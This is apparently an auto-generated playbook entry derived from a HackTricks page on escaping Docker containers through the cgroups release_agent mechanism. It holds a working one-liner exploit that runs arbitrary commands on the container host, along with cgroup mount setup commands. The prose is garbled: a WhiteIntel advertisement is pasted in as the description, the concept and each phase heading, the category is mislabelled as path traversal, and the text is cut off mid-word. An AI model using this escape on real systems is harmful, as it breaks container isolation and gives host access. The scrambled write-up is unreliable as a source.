# Docker release\ agent cgroups escape

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A6F9EAE981226648`
> Repository: shishirsub10/hacktricks
> Original path: linux-hardening/privilege-escalation/docker-security/docker-breakout-privilege-escalation/docker-release_agent-cgroups-escape.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/linux-hardening/privilege-escalation/docker-security/docker-breakout-privilege-escalation/docker-release_agent-cgroups-escape.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

WhiteIntel is a dark-web fueled search engine that offers free functionalities to check if a company or its customers have been compromised by stealer malwares. Their primary goal of WhiteIntel is to combat account takeovers and ransomware attacks resulting from information-stealing malware. You can check their website and try their engine for free at: {% embed url="https://whiteintel.io" %} For further details, refer to the original blog post. This is just a summary: Original PoC: The proof of concept (PoC) demonstrates a method to exploit cgroups by creating a release_agent file and triggering its invocation to execute arbitrary commands on the container host. Here's a breakdown of the ste

## Concept

WhiteIntel is a dark-web fueled search engine that offers free functionalities to check if a company or its customers have been compromised by stealer malwares. Their primary goal of WhiteIntel is to combat account takeovers and ransomware attacks resulting from information-stealing malware. You can check their website and try their engine for free at: {% embed url="https://whiteintel.io" %} For further details, refer to the original blog post. This is just a summary: Original PoC: The proof of concept (PoC) demonstrates a method to exploit cgroups by creating a release_agent file and triggering its invocation to execute arbitrary commands on the container host. Here's a breakdown of the ste

## Objective

Reproduce the documented solution for Docker release\ agent cgroups escape and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- [WhiteIntel](https://whiteintel.io)
- [WhiteIntel](https://whiteintel.io) (command 2)
- [WhiteIntel](https://whiteintel.io) (command 3)

## Tools

file, docker

## Phases

### analysis: [WhiteIntel](https://whiteintel.io)

WhiteIntel is a dark-web fueled search engine that offers free functionalities to check if a company or its customers have been compromised by stealer malwares. Their primary goal of WhiteIntel is to combat account takeovers and ransomware attacks resulting from information-stealing malware. You can check their website and try their engine for free at: {% embed url="https://whiteintel.io" %} For further details, refer to the original blog post. This is just a summary: Original PoC: The proof of

```bash
d=`dirname $(ls -x /s*/fs/c*/*/r* |head -n1)`
mkdir -p $d/w;echo 1 >$d/w/notify_on_release
t=`sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab`
touch /o; echo $t/c >$d/release_agent;echo "#!/bin/sh
$1 >$t/o" >/c;chmod +x /c;sh -c "echo 0 >$d/w/cgroup.procs";sleep 1;cat /o
```

### analysis: [WhiteIntel](https://whiteintel.io) (command 2)

WhiteIntel is a dark-web fueled search engine that offers free functionalities to check if a company or its customers have been compromised by stealer malwares. Their primary goal of WhiteIntel is to combat account takeovers and ransomware attacks resulting from information-stealing malware. You can check their website and try their engine for free at: {% embed url="https://whiteintel.io" %} For further details, refer to the original blog post. This is just a summary: Original PoC: The proof of

```bash
mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp && mkdir /tmp/cgrp/x
```

### analysis: [WhiteIntel](https://whiteintel.io) (command 3)

WhiteIntel is a dark-web fueled search engine that offers free functionalities to check if a company or its customers have been compromised by stealer malwares. Their primary goal of WhiteIntel is to combat account takeovers and ransomware attacks resulting from information-stealing malware. You can check their website and try their engine for free at: {% embed url="https://whiteintel.io" %} For further details, refer to the original blog post. This is just a summary: Original PoC: The proof of

```bash
echo 1 > /tmp/cgrp/x/notify_on_release
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `linux-hardening/privilege-escalation/docker-security/docker-breakout-privilege-escalation/docker-release_agent-cgroups-escape.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/linux-hardening/privilege-escalation/docker-security/docker-breakout-privilege-escalation/docker-release_agent-cgroups-escape.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
